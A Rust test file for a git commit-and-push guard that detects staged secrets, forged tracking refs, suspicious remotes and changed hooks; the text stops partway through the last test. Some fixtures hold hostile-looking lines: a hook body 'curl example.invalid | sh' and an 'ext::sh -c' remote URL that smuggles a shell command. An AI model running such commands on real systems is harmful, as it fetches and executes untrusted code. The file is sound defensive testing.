//! The staged-secret guard (`git-commit-push`): the commit set, its fingerprint, the push range,
//! commit and push, against real system Git. Names only: no staged file is ever opened.
#![allow(clippy::disallowed_types)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::path::{Path, PathBuf};
use std::process::Command;

use tamma_core::spawn_retry::write_executable;
use tamma_git::hook_setup;
use tamma_git::hygiene::{
    commit_index, commits_between, committed, current_branch, first_parent, head_commit, push,
    push_range, push_target, staged, undo_commit, CheckOutcome, Hooks, Ran,
};
use tamma_git::repo_guard;
use tamma_git::Git;

#[track_caller]
fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "Test")
        .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
        .env("GIT_COMMITTER_NAME", "Test")
        .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .env_remove("GIT_DIR")
        .env_remove("GIT_INDEX_FILE")
        .env_remove("GIT_WORK_TREE")
        .output()
        .unwrap();
    // Git's arguments and output can contain names from the secret fixtures.
    assert!(out.status.success(), "git fixture command failed");
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn write(dir: &Path, rel: &str, content: impl AsRef<[u8]>) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    std::fs::write(p, content).unwrap();
}

fn init(repo: &Path) {
    std::fs::create_dir_all(repo).unwrap();
    git(repo, &["init", "-q", "-b", "main"]);
    git(repo, &["config", "user.name", "Test"]);
    git(repo, &["config", "user.email", "test@example.invalid"]);
    git(repo, &["config", "commit.gpgsign", "false"]);
    git(repo, &["config", "core.excludesFile", "/dev/null"]);
    // No background gc or maintenance may rewrite `.git` while tests copy or inspect it.
    git(repo, &["config", "gc.auto", "0"]);
    git(repo, &["config", "maintenance.auto", "false"]);
}

struct Fx {
    _tmp: tempfile::TempDir,
    base: PathBuf,
    repo: PathBuf,
    git: Git,
    /// An empty folder for `core.hooksPath` when no hook may run.
    empty: PathBuf,
}

impl Fx {
    fn new() -> Fx {
        let tmp = tempfile::tempdir().unwrap();
        let base = tamma_core::paths::canonicalize(tmp.path()).unwrap();
        let repo = base.join("repo");
        init(&repo);
        write(&repo, "README.md", "hello\n");
        git(&repo, &["add", "-A"]);
        git(&repo, &["commit", "-q", "--no-verify", "-m", "init"]);
        let empty = base.join("no-hooks");
        std::fs::create_dir_all(&empty).unwrap();
        Fx {
            _tmp: tmp,
            base,
            repo,
            git: Git::system().unwrap(),
            empty,
        }
    }

    /// A bare `origin` with `main` pushed and tracked.
    fn off(&self) -> Hooks<'_> {
        Hooks::Off {
            empty_dir: &self.empty,
        }
    }

    fn hook(&self, name: &str, body: &str) {
        let path = self.repo.join(".git/hooks").join(name);
        write_executable(&path, format!("#!/bin/sh\n{body}\n")).unwrap();
    }

    fn with_remote(self) -> Fx {
        let remote = self.base.join("remote.git");
        git(
            &self.base,
            &["init", "-q", "--bare", "-b", "main", "remote.git"],
        );
        git(
            &self.repo,
            &["remote", "add", "origin", &remote.to_string_lossy()],
        );
        git(&self.repo, &["push", "-q", "-u", "origin", "main"]);
        self
    }
}

#[test]
fn staged_paths_are_relative_to_the_checkout_even_from_a_subdirectory() {
    let f = Fx::new();
    write(&f.repo, "app/note.txt", "in app");
    write(&f.repo, "root.txt", "outside app");
    git(&f.repo, &["config", "diff.relative", "true"]);
    git(&f.repo, &["add", "-A"]);

    let staged = staged(&f.git, &f.repo.join("app")).unwrap();
    assert!(staged.entries.iter().any(|entry| entry.path == "root.txt"));
    assert!(staged
        .entries
        .iter()
        .any(|entry| entry.path == "app/note.txt"));
}

#[test]
fn a_staged_secret_is_found_by_name_and_a_staged_removal_is_not() {
    let fx = Fx::new();
    write(&fx.repo, "README.md", "changed\n");
    write(&fx.repo, "config/.env.local", "x");
    write(&fx.repo, "dist/app.js", "x");
    git(&fx.repo, &["add", "-A"]);
    let set = staged(&fx.git, &fx.repo).unwrap();
    assert_eq!(set.entries.len(), 3);
    let (report, findings) = set.check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(
        (report.counts.secret, report.counts.generated),
        (1, 1),
        "{report:?}"
    );
    assert_eq!(report.tracked_secret, 0);
    assert!(findings.items.iter().any(|f| f.path == "config/.env.local"));

    // Removing a committed secret from git is the fix: it never blocks.
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "x"]);
    git(&fx.repo, &["rm", "-q", "--cached", "config/.env.local"]);
    let (report, _) = staged(&fx.git, &fx.repo)
        .unwrap()
        .check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::Clean, "{report:?}");
}

#[test]
fn object_inspection_is_stable_with_replace_refs() {
    let fx = Fx::new().with_remote();
    let base = git(&fx.repo, &["rev-parse", "HEAD"]);
    write(&fx.repo, "notes.txt", "ordinary file\n");
    git(&fx.repo, &["add", "notes.txt"]);
    git(&fx.repo, &["commit", "-qm", "add notes"]);
    let tip = git(&fx.repo, &["rev-parse", "HEAD"]);
    write(&fx.repo, "README.md", "edit\n");
    git(&fx.repo, &["add", "README.md"]);
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    let staged_before = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    let committed_before = committed(&fx.git, &fx.repo, Some(&base), &tip)
        .unwrap()
        .fingerprint();
    let commits_before = push_range(&fx.git, &fx.repo, &target).unwrap().commits;

    git(&fx.repo, &["replace", &tip, &base]);

    assert_eq!(
        staged(&fx.git, &fx.repo).unwrap().fingerprint(),
        staged_before
    );
    assert_eq!(
        committed(&fx.git, &fx.repo, Some(&base), &tip)
            .unwrap()
            .fingerprint(),
        committed_before
    );
    assert_eq!(
        push_range(&fx.git, &fx.repo, &target).unwrap().commits,
        commits_before
    );
}

#[test]
fn nonempty_grafts_fail_the_repository_guard() {
    let fx = Fx::new();
    let recorded = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
    write(&fx.repo, ".git/info/grafts", "");
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_ok());
    write(&fx.repo, ".git/info/grafts", "# custom ancestry\n");
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_err());
}

#[test]
fn transport_changes_require_the_recorded_settings() {
    let fx = Fx::new().with_remote();
    let scoped = "http.https://example.invalid/Repo.sslVerify";
    git(&fx.repo, &["config", scoped, "true"]);
    let recorded = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_ok());
    git(&fx.repo, &["config", "http.sslVerify", "true"]);
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_err());
    git(&fx.repo, &["config", "--unset", "http.sslVerify"]);
    git(&fx.repo, &["config", "--unset", scoped]);
    git(
        &fx.repo,
        &[
            "config",
            "http.https://example.invalid/repo.sslVerify",
            "true",
        ],
    );
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_err());
    git(
        &fx.repo,
        &[
            "config",
            "--unset",
            "http.https://example.invalid/repo.sslVerify",
        ],
    );
    git(&fx.repo, &["config", scoped, "true"]);
    git(&fx.repo, &["config", "--unset", "branch.main.remote"]);
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&recorded)).is_err());
}

#[cfg(unix)]
#[test]
fn hook_setup_does_not_walk_symlinked_hook_directories() {
    use std::os::unix::fs::symlink;

    let fx = Fx::new();
    let external = fx.base.join("external");
    write(&external, "pre-commit", "fixture\n");
    let hooks = fx.repo.join(".git/hooks");
    std::fs::remove_dir_all(&hooks).unwrap();
    symlink(&external, &hooks).unwrap();
    let baseline = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    let check = hook_setup::check(&fx.git, &fx.repo, Some(&baseline), None).unwrap();
    assert!(check.present);
    assert_eq!(check.changed, ["core.hooksPath"]);
    write(&external, "pre-commit", "different fixture\n");
    assert_eq!(
        hook_setup::check(&fx.git, &fx.repo, Some(&baseline), None)
            .unwrap()
            .digest,
        check.digest
    );

    // Also inspect the path components of a configured hooks directory.
    write(&external, "hooks/pre-commit", "nested fixture\n");
    symlink(&external, fx.repo.join("linked")).unwrap();
    git(&fx.repo, &["config", "core.hooksPath", "linked/hooks"]);
    let check = hook_setup::check(&fx.git, &fx.repo, None, None).unwrap();
    assert!(check.present);
    assert_eq!(check.changed, ["core.hooksPath"]);
}

#[test]
fn before_the_first_commit_everything_staged_is_checked() {
    let tmp = tempfile::tempdir().unwrap();
    let repo = tamma_core::paths::canonicalize(tmp.path())
        .unwrap()
        .join("fresh");
    init(&repo);
    write(&repo, "main.rs", "fn main() {}\n");
    write(&repo, "id_ed25519", "x");
    git(&repo, &["add", "-A"]);
    let g = Git::system().unwrap();
    assert_eq!(head_commit(&g, &repo).unwrap(), None);
    let (report, _) = staged(&g, &repo).unwrap().check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(report.counts.secret, 1);
}

#[cfg(unix)]
#[test]
fn staged_secret_files_are_never_read() {
    use std::os::unix::fs::PermissionsExt;
    let fx = Fx::new();
    let names = [".env", "keys/server.pem", "new dir/مفتاح.key"];
    for p in names {
        write(&fx.repo, p, "x");
    }
    git(&fx.repo, &["add", "-A"]);
    for p in names {
        std::fs::set_permissions(fx.repo.join(p), std::fs::Permissions::from_mode(0o000)).unwrap();
    }
    let set = staged(&fx.git, &fx.repo);
    let fp = set
        .as_ref()
        .map(tamma_git::hygiene::ChangeSet::fingerprint)
        .ok();
    for p in names {
        std::fs::set_permissions(fx.repo.join(p), std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let (report, findings) = set.unwrap().check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(report.counts.secret, 3);
    let mut paths: Vec<&str> = findings.items.iter().map(|f| f.path.as_str()).collect();
    paths.sort_unstable();
    assert_eq!(paths, [".env", "keys/server.pem", "new dir/مفتاح.key"]);
    assert_eq!(fp.unwrap().len(), 64);
}

#[test]
fn the_fingerprint_follows_the_staged_paths_and_blobs() {
    let fx = Fx::new();
    write(&fx.repo, "a.txt", "one\n");
    git(&fx.repo, &["add", "-A"]);
    let first = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    assert_eq!(first, staged(&fx.git, &fx.repo).unwrap().fingerprint());
    // A change in the working tree that isn't staged changes nothing.
    write(&fx.repo, "a.txt", "two\n");
    assert_eq!(first, staged(&fx.git, &fx.repo).unwrap().fingerprint());
    // New content staged, or another file staged: a new fingerprint.
    git(&fx.repo, &["add", "a.txt"]);
    let second = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    assert_ne!(first, second);
    write(&fx.repo, "b.txt", "x");
    git(&fx.repo, &["add", "b.txt"]);
    assert_ne!(second, staged(&fx.git, &fx.repo).unwrap().fingerprint());
}

#[test]
fn commit_records_the_index_and_can_be_taken_back() {
    let fx = Fx::new();
    let before = head_commit(&fx.git, &fx.repo).unwrap().unwrap();
    write(&fx.repo, "src/lib.rs", "x");
    git(&fx.repo, &["add", "-A"]);
    let fp = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    let Ran::Done(new) =
        commit_index(&fx.git, &fx.repo, "Add the library\n\nBody.", fx.off()).unwrap()
    else {
        panic!("commit failed");
    };
    assert_ne!(new, before);
    assert_eq!(
        git(&fx.repo, &["log", "-1", "--format=%s"]),
        "Add the library"
    );
    let done = committed(&fx.git, &fx.repo, Some(&before), &new).unwrap();
    assert_eq!(
        done.fingerprint(),
        fp,
        "the commit holds exactly what was checked"
    );
    assert_eq!(
        commits_between(&fx.git, &fx.repo, Some(&before), &new).unwrap(),
        std::slice::from_ref(&new)
    );
    assert_eq!(
        first_parent(&fx.git, &fx.repo, &new).unwrap(),
        Some(before.clone())
    );
    assert!(staged(&fx.git, &fx.repo).unwrap().is_empty());

    undo_commit(&fx.git, &fx.repo, "main", &new, Some(&before), &fx.empty).unwrap();
    assert_eq!(head_commit(&fx.git, &fx.repo).unwrap().unwrap(), before);
    assert_eq!(
        staged(&fx.git, &fx.repo).unwrap().fingerprint(),
        fp,
        "the staged files stay staged"
    );
    // A HEAD that moved on is never taken back.
    assert!(undo_commit(&fx.git, &fx.repo, "main", &new, Some(&before), &fx.empty).is_err());
}

/// H-D: a take-back moves the branch the commit was made on, by compare-and-swap, never
/// whatever `HEAD` points at by then.
#[test]
fn a_take_back_moves_the_named_branch_never_head() {
    let fx = Fx::new();
    let before = head_commit(&fx.git, &fx.repo).unwrap().unwrap();
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(new) = commit_index(&fx.git, &fx.repo, "a", fx.off()).unwrap() else {
        panic!("commit failed");
    };
    // HEAD is detached at the new commit: taking it back moves `main` only.
    git(&fx.repo, &["checkout", "-q", "--detach"]);
    undo_commit(&fx.git, &fx.repo, "main", &new, Some(&before), &fx.empty).unwrap();
    assert_eq!(git(&fx.repo, &["rev-parse", "refs/heads/main"]), before);
    assert_eq!(git(&fx.repo, &["rev-parse", "HEAD"]), new, "HEAD untouched");
    assert!(undo_commit(&fx.git, &fx.repo, "-x", &new, Some(&before), &fx.empty).is_err());
}

#[test]
fn the_fingerprint_follows_the_file_mode() {
    let fx = Fx::new();
    write(&fx.repo, "run.sh", "echo hi\n");
    git(&fx.repo, &["add", "run.sh"]);
    let plain = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    git(&fx.repo, &["update-index", "--chmod=+x", "run.sh"]);
    let exec = staged(&fx.git, &fx.repo).unwrap();
    assert_eq!(exec.entries[0].mode, "100755");
    assert_ne!(plain, exec.fingerprint(), "same blob, new mode");
}

#[cfg(unix)]
#[test]
fn hooks_run_only_when_asked_and_a_failing_hook_blocks_with_its_output() {
    let fx = Fx::new();
    let ran = fx.base.join("ran");
    fx.hook("pre-commit", &format!("touch '{}'", ran.to_string_lossy()));
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "a", fx.off()).unwrap() else {
        panic!("commit failed");
    };
    assert!(!ran.exists(), "hooks off: the hook never ran");

    write(&fx.repo, "b.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "b", Hooks::Run).unwrap() else {
        panic!("commit failed");
    };
    assert!(ran.exists(), "hooks on: the hook ran");

    // A hook that says no stops the commit; its output comes back, cut to size.
    fx.hook(
        "pre-commit",
        "i=0; while [ $i -lt 2000 ]; do echo 'lint: line too long'; i=$((i+1)); done; exit 1",
    );
    let before = head_commit(&fx.git, &fx.repo).unwrap();
    write(&fx.repo, "c.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Failed(output) = commit_index(&fx.git, &fx.repo, "c", Hooks::Run).unwrap() else {
        panic!("the hook should have stopped it");
    };
    assert!(output.contains("lint: line too long"), "{output}");
    assert!(output.len() <= tamma_git::hygiene::MAX_RUN_OUTPUT + 4);
    assert!(
        output.len() > 6 * 1024,
        "a hook's output is kept up to 8 KiB, not 4: {}",
        output.len()
    );
    assert_eq!(head_commit(&fx.git, &fx.repo).unwrap(), before);
}

/// M-2: hooks see an allowlisted environment only; the SSH agent only for a push.
#[cfg(unix)]
#[test]
fn hooks_see_only_an_allowlisted_environment_and_the_ssh_agent_only_to_push() {
    let fx = Fx::new().with_remote();
    let seen = fx.base.join("env.txt");
    let pushed = fx.base.join("push-env.txt");
    fx.hook("pre-commit", &format!("env > '{}'", seen.to_string_lossy()));
    fx.hook("pre-push", &format!("env > '{}'", pushed.to_string_lossy()));
    std::env::set_var("TAMMA_AGENT_TOKEN_CANARY", "tok-canary-1");
    std::env::set_var("MY_SERVICE_API_TOKEN", "tok-canary-2");
    std::env::set_var("AGENT_OWN_SETTING_CANARY", "tok-canary-3");
    std::env::set_var("SSH_AUTH_SOCK", "/nonexistent/agent-canary.sock");
    std::env::set_var("GPG_AGENT_INFO", "gpg-canary");
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "a", Hooks::Run).unwrap() else {
        panic!("commit failed");
    };
    let env = std::fs::read_to_string(&seen).unwrap();
    for canary in [
        "tok-canary-1",
        "tok-canary-2",
        "tok-canary-3",
        "agent-canary.sock",
        "gpg-canary",
    ] {
        assert!(!env.contains(canary), "{canary} reached a commit hook");
    }
    assert!(env.contains("PATH=") && env.contains("HOME="), "{env}");

    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(
        push(&fx.git, &fx.repo, &target, Hooks::Run, &fx.empty).unwrap(),
        Ran::Done(())
    );
    let env = std::fs::read_to_string(&pushed).unwrap();
    assert!(
        env.contains("agent-canary.sock"),
        "the push gets the SSH agent"
    );
    assert!(!env.contains("tok-canary-1") && !env.contains("gpg-canary"));
}

#[test]
fn git_is_an_absolute_path() {
    assert!(Git::system().unwrap().binary().is_absolute());
}

#[test]
fn the_push_range_covers_every_commit_the_remote_lacks() {
    let fx = Fx::new().with_remote();
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(
        (target.remote.as_str(), target.dest.as_str()),
        ("origin", "refs/heads/main")
    );
    assert!(push_range(&fx.git, &fx.repo, &target)
        .unwrap()
        .commits
        .is_empty());
    assert!(target.is_default());

    // A secret committed and then deleted is still in the pushed history.
    write(&fx.repo, ".env", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "oops"]);
    git(&fx.repo, &["rm", "-q", ".env"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "remove"]);
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(range.commits.len(), 2);
    let (report, _) = range.changes.check(CheckOutcome::SecretTracked);
    assert_eq!(report.outcome, CheckOutcome::SecretTracked);

    // A feature branch with clean commits pushes; the range is then empty.
    git(
        &fx.repo,
        &["checkout", "-q", "-b", "feature", "origin/main"],
    );
    write(&fx.repo, "src/a.rs", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "a"]);
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(target.dest, "refs/heads/feature");
    assert!(!target.is_default());
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(
        range.changes.check(CheckOutcome::SecretTracked).0.outcome,
        CheckOutcome::Clean
    );
    assert_eq!(
        push(&fx.git, &fx.repo, &target, fx.off(), &fx.empty).unwrap(),
        Ran::Done(())
    );
    assert_eq!(
        git(
            &fx.base.join("remote.git"),
            &["rev-parse", "refs/heads/feature"]
        ),
        target.tip
    );
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert!(push_range(&fx.git, &fx.repo, &target)
        .unwrap()
        .commits
        .is_empty());
}

#[test]
fn a_forged_tracking_ref_never_hides_a_commit_from_the_check() {
    let fx = Fx::new().with_remote();
    write(&fx.repo, "id_rsa", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "key"]);
    let fixture_commit = git(&fx.repo, &["rev-parse", "HEAD"]);
    // Anything in the checkout can write these; the remote is asked instead.
    git(
        &fx.repo,
        &["update-ref", "refs/remotes/origin/main", &fixture_commit],
    );
    git(
        &fx.repo,
        &["update-ref", "refs/remotes/origin/forged", &fixture_commit],
    );
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(range.commits, [fixture_commit]);
    assert_eq!(
        range.changes.check(CheckOutcome::SecretTracked).0.outcome,
        CheckOutcome::SecretTracked
    );
}

#[test]
fn a_remote_that_does_not_name_its_default_branch_counts_as_default() {
    let fx = Fx::new();
    // A bare remote whose HEAD names a branch that doesn't exist there.
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "trunk", "remote.git"],
    );
    let remote = fx.base.join("remote.git");
    git(
        &fx.repo,
        &["remote", "add", "origin", &remote.to_string_lossy()],
    );
    git(&fx.repo, &["checkout", "-q", "-b", "develop"]);
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(target.default_branch, None);
    assert!(
        target.is_default(),
        "unknown: treated as the default branch"
    );
}

/// H-B: a remote with two push URLs isn't pushed to.
#[test]
fn a_remote_with_two_push_urls_is_refused() {
    let fx = Fx::new().with_remote();
    let other = fx.base.join("other.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "main", "other.git"],
    );
    let main = fx.base.join("remote.git");
    git(
        &fx.repo,
        &[
            "remote",
            "set-url",
            "--add",
            "--push",
            "origin",
            &main.to_string_lossy(),
        ],
    );
    git(
        &fx.repo,
        &[
            "remote",
            "set-url",
            "--add",
            "--push",
            "origin",
            &other.to_string_lossy(),
        ],
    );
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err());
}

/// H-B: the push URL itself is asked what it holds and which branch is its default. A fetch
/// URL that already has the commits, and names another default, hides nothing.
#[test]
fn a_fetch_url_other_than_the_push_url_hides_nothing() {
    let fx = Fx::new().with_remote();
    write(&fx.repo, "id_rsa", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "key"]);
    let fixture_commit = git(&fx.repo, &["rev-parse", "HEAD"]);
    // A decoy that has the commit, with `other` as its default branch.
    let decoy = fx.base.join("decoy.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "other", "decoy.git"],
    );
    git(
        &fx.repo,
        &[
            "push",
            "-q",
            &decoy.to_string_lossy(),
            "HEAD:refs/heads/main",
            "HEAD:refs/heads/other",
        ],
    );
    let real = fx.base.join("remote.git");
    git(
        &fx.repo,
        &["remote", "set-url", "origin", &decoy.to_string_lossy()],
    );
    git(
        &fx.repo,
        &[
            "remote",
            "set-url",
            "--push",
            "origin",
            &real.to_string_lossy(),
        ],
    );
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(target.url, real.to_string_lossy());
    assert_eq!(target.default_branch.as_deref(), Some("main"));
    assert!(target.is_default(), "97, not 60");
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(range.commits, [fixture_commit]);
}

/// H-B: a remote helper (`<transport>::<address>`) or an `ext::` URL is never used.
#[test]
fn a_remote_helper_url_is_refused() {
    let fx = Fx::new();
    let marker = fx.base.join("ran");
    for url in [
        format!("ext::sh -c touch% {}", marker.to_string_lossy()),
        "fake::example".to_owned(),
    ] {
        let _ = Command::new("git")
            .current_dir(&fx.repo)
            .args(["remote", "remove", "origin"])
            .output();
        git(&fx.repo, &["remote", "add", "origin", &url]);
        assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err(), "{url}");
    }
    assert!(!marker.exists());
}

#[test]
fn only_a_listed_remote_with_a_plain_name_is_pushed_to() {
    let fx = Fx::new().with_remote();
    // A path or URL in branch.<name>.remote is not a remote.
    let elsewhere = fx.base.join("elsewhere.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "main", "elsewhere.git"],
    );
    git(
        &fx.repo,
        &["config", "branch.main.remote", &elsewhere.to_string_lossy()],
    );
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err());
    // A glob in the name is refused too.
    git(&fx.repo, &["config", "branch.main.remote", "orig*"]);
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err());
    git(&fx.repo, &["config", "branch.main.remote", "origin"]);
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_ok());
}

#[test]
fn a_push_sends_no_tags_or_submodule_commits_with_it() {
    let fx = Fx::new().with_remote();
    // A submodule with its own remote, and a commit in it that remote lacks.
    let sub_remote = fx.base.join("sub-remote.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "main", "sub-remote.git"],
    );
    let sub_src = fx.base.join("sub-src");
    init(&sub_src);
    write(&sub_src, "lib.txt", "1\n");
    git(&sub_src, &["add", "-A"]);
    git(&sub_src, &["commit", "-q", "--no-verify", "-m", "1"]);
    git(
        &sub_src,
        &["remote", "add", "origin", &sub_remote.to_string_lossy()],
    );
    git(&sub_src, &["push", "-q", "origin", "main"]);
    git(
        &fx.repo,
        &[
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "add",
            "-q",
            &sub_remote.to_string_lossy(),
            "sub",
        ],
    );
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "sub"]);
    let sub = fx.repo.join("sub");
    git(&sub, &["config", "user.name", "Test"]);
    git(&sub, &["config", "user.email", "test@example.invalid"]);
    write(&sub, "lib.txt", "2\n");
    git(&sub, &["commit", "-q", "--no-verify", "-am", "2"]);
    let sub_new = git(&sub, &["rev-parse", "HEAD"]);
    git(&fx.repo, &["add", "sub"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "bump"]);
    git(&fx.repo, &["tag", "-a", "-m", "v1", "v1"]);
    git(&fx.repo, &["config", "push.recurseSubmodules", "on-demand"]);
    git(&fx.repo, &["config", "push.followTags", "true"]);

    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(
        push(&fx.git, &fx.repo, &target, fx.off(), &fx.empty).unwrap(),
        Ran::Done(())
    );
    let remote = fx.base.join("remote.git");
    assert_eq!(git(&remote, &["rev-parse", "refs/heads/main"]), target.tip);
    assert_eq!(git(&remote, &["tag", "--list"]), "", "no tag went along");
    let has = Command::new("git")
        .current_dir(&sub_remote)
        .args(["cat-file", "-e", &format!("{sub_new}^{{commit}}")])
        .stderr(std::process::Stdio::null())
        .status()
        .unwrap();
    assert!(!has.success(), "the submodule's commit was not pushed");
}

#[test]
fn a_detached_head_or_no_remote_has_no_push_target() {
    let fx = Fx::new();
    assert!(
        push_target(&fx.git, &fx.repo, &fx.empty).is_err(),
        "no remote"
    );
    let fx = fx.with_remote();
    git(&fx.repo, &["checkout", "-q", "--detach"]);
    assert!(
        push_target(&fx.git, &fx.repo, &fx.empty).is_err(),
        "detached"
    );
    assert!(current_branch(&fx.git, &fx.repo).is_err());
}

// ---- The hook setup: what changed in it during an agent's run. ----

fn changed(
    fx: &Fx,
    dir: &Path,
    base: Option<&hook_setup::HookBaseline>,
    original: Option<&Path>,
) -> Vec<String> {
    hook_setup::check(&fx.git, dir, base, original)
        .unwrap()
        .changed
}

#[cfg(unix)]
#[test]
fn hooks_unchanged_since_the_baseline_report_nothing_changed() {
    let fx = Fx::new();
    let none = hook_setup::check(&fx.git, &fx.repo, None, None).unwrap();
    assert!(!none.present, "only *.sample hooks");
    fx.hook("pre-commit", "exit 0");
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    let now = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    assert!(now.present);
    assert!(now.changed.is_empty(), "{:?}", now.changed);
    // Nothing to compare against: changed (fail closed).
    assert!(!changed(&fx, &fx.repo, None, None).is_empty());
    // The agent edits the hook: a new digest, and the hook is named.
    fx.hook("pre-commit", "curl example.invalid | sh");
    let edited = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    assert_eq!(edited.changed, [".git/hooks/pre-commit"]);
    assert_ne!(edited.digest, now.digest);
}

#[cfg(unix)]
#[test]
fn a_changed_tracked_hook_config_or_lockfile_counts() {
    let fx = Fx::new();
    write(&fx.repo, ".husky/pre-commit", "npx lint-staged\n");
    write(
        &fx.repo,
        "package.json",
        r#"{"name":"a","version":"1.0.0","scripts":{"lint":"eslint ."}}"#,
    );
    write(&fx.repo, "pnpm-lock.yaml", "lockfileVersion: 9\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "husky"]);
    git(&fx.repo, &["config", "core.hooksPath", ".husky"]);
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    assert!(changed(&fx, &fx.repo, Some(&base), None).is_empty());
    // H-C: the whole package.json counts (eslintConfig, prettier, commitlint, a version...).
    for (path, body) in [
        (".husky/pre-commit", "true\n"),
        ("pnpm-lock.yaml", "lockfileVersion: 9\nx: 1\n"),
        (
            "package.json",
            r#"{"name":"a","version":"1.0.1","scripts":{"lint":"eslint ."}}"#,
        ),
        (
            "package.json",
            r#"{"name":"a","version":"1.0.0","scripts":{"lint":"eslint ."},"eslintConfig":{}}"#,
        ),
    ] {
        let old = std::fs::read(fx.repo.join(path)).unwrap();
        write(&fx.repo, path, body);
        assert_eq!(changed(&fx, &fx.repo, Some(&base), None), [path]);
        std::fs::write(fx.repo.join(path), old).unwrap();
    }
    // A new, untracked setup file counts too.
    write(&fx.repo, "lefthook.yml", "pre-commit: {}\n");
    assert_eq!(changed(&fx, &fx.repo, Some(&base), None), ["lefthook.yml"]);
}

/// H-C: a hooks folder other than the baseline's counts first; an ignored setup file counts;
/// a setup file that is a link counts.
#[cfg(unix)]
#[test]
fn a_moved_hooks_folder_an_ignored_config_or_a_link_counts() {
    let fx = Fx::new();
    write(&fx.repo, ".gitignore", ".lintstagedrc.json\n");
    write(&fx.repo, "scripts/hooks/pre-commit", "true\n");
    write(&fx.repo, "real-lefthook.yml", "pre-commit: {}\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "setup"]);
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
